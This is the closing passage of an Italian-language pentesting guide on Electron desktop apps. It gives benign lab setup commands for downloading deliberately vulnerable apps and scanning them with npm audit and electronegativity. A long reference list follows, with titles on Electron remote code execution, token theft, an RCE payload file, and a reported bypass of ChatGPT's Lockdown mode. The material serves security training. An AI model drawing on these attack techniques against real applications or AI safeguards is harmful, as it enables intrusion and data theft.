In [https://www.youtube.com/watch?v=xILfQGkLXQo\&t=22s](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s) puoi trovare un laboratorio per sfruttare app Electron vulnerabili.<sup>[[4]](#references)</sup>

Questi comandi ti aiutano a svolgere il laboratorio:

```bash
# Download apps from these URLs
# Vuln to nodeIntegration
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable1.zip
# Vuln to contextIsolation via preload script
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable2.zip
# Vulnerable to IPC-based RCE
https://training.7asecurity.com/ma/webinar/desktop-xss-rce/apps/vulnerable3.zip

# Get inside the electron app and check for vulnerabilities
npm audit

# How to use electronegativity
npm install @doyensec/electronegativity -g
electronegativity -i vulnerable1

# Run an application from source code
npm install -g electron
cd vulnerable1
npm install
npm start
```

Indirizzo pubblicato in precedenza per i segnalibri esistenti: [App desktop Electron](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/electron-desktop-apps/index.html#rce-xss--contextisolation). Il percorso dell’intera pagina reindirizza qui; il frammento storico non è mantenuto.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Phishing e furto di credenziali nelle applicazioni Electron](https://shabarkin.medium.com/unsafe-content-loading-electron-js-76296b6ac028)
- [2] [Lettura arbitraria di file nell’app desktop Facebook Messenger](https://medium.com/@renwa/facebook-messenger-desktop-app-arbitrary-file-read-db2374550f6d)
- [3] [Electron: abuso della mancanza di isolamento del contesto - CureCon (en)](https://speakerdeck.com/masatokinugawa/electron-abusing-the-lack-of-context-isolation-curecon-en?slide=8)
- [4] [Workshop: hacking delle moderne app desktop con XSS e RCE](https://www.youtube.com/watch?v=xILfQGkLXQo&t=22s)
- [5] [awesome-electronjs-hacking - una raccolta curata di risorse sulla sicurezza (e insicurezza) di Electron.js](https://github.com/doyensec/awesome-electronjs-hacking)
- [6] [Uso improprio delle API di Electron: la prima scelta di un attaccante](https://blog.doyensec.com/2021/02/16/electron-apis-misuse.html)
- [7] [Payload RCE per Electron nodeIntegration](https://7as.es/electron/nodeIntegration_rce.txt)
- [8] [RCE con un clic nelle applicazioni Electron](https://shabarkin.medium.com/1-click-rce-in-electron-applications-79b52e1fe8b8)
- [9] [I pericoli di shell.openExternal() di Electron: molti modi per ottenere l’esecuzione di codice da remoto](https://benjamin-altpeter.de/shell-openexternal-dangers/)
- [10] [Consenti URL arbitrari, aspettati l’esecuzione di codice arbitrario](https://positive.security/blog/url-open-rce#windows-10-19042)
- [11] [Ottenere RCE in un famoso strumento di chat giapponese con una funzionalità obsoleta di Electron](https://flatt.tech/research/posts/escaping-electron-isolation-with-obsolete-feature/)
- [12] [Discord Desktop - Esecuzione di codice da remoto](https://blog.electrovolt.io/posts/discord-rce/)
- [13] [Visual Studio Code - Esecuzione di codice da remoto in modalità limitata (CVE-2021-43908)](https://blog.electrovolt.io/posts/vscode-rce/)
- [14] [Furto del token GitHub con un clic tramite iniezione di eventi da tastiera nelle Webview di VS Code](https://blog.ammaraskar.com/github-token-stealing)
- [15] [Problema VS Code #319593: le Webview possono attivare scorciatoie da tastiera arbitrarie nel workbench principale](https://github.com/microsoft/vscode/issues/319593)
- [16] [PR VS Code #319705: confermare l’apertura dei notebook e smettere di accettare il contesto di installExtension fornito dal chiamante](https://github.com/microsoft/vscode/pull/319705)
- [17] [PR VS Code #319813: bloccare la ridistribuzione programmatica di eventi di pressione dei tasti/clic nelle Webview dei notebook](https://github.com/microsoft/vscode/pull/319813)
- [18] [VS Code 1.89 / estensioni negli spazi di lavoro locali](https://code.visualstudio.com/updates/v1_89#_local-workspace-extensions)
- [19] [APPSEC Cali 2018 - MarkDoom: come ho hackerato ogni IDE principale in 2 settimane](https://www.youtube.com/watch?v=a-YnG3Mx-Tg)
- [20] [ElectroVolt: compromissione di app desktop diffuse e scoperta di nuove superfici di attacco in Electron](https://www.youtube.com/watch?v=Tzo8ucHA5xw&list=PLH15HpR5qRsVKcKwvIl-AzGfRqKyx--zq&index=81)
- [21] [Sicurezza di Electron](https://www.electronjs.org/docs/latest/tutorial/security)
- [22] [webPreferences di Electron BrowserWindow](https://www.electronjs.org/docs/latest/api/browser-window#new-browserwindowoptions)
- [23] [REA: decodifica inversa di qualsiasi cosa](https://github.com/morluto/rea)
- [24] [Ricostruzione di artefatti JavaScript con REA](https://github.com/morluto/rea/blob/main/docs/javascript-artifact-reconstruction.md)
- [25] [Flussi di lavoro per applicazioni JavaScript a più livelli con REA](https://github.com/morluto/rea/blob/main/docs/javascript-application-workflows.md)
- [26] [Check Point Research – Bypass della modalità Lockdown di ChatGPT](https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/)
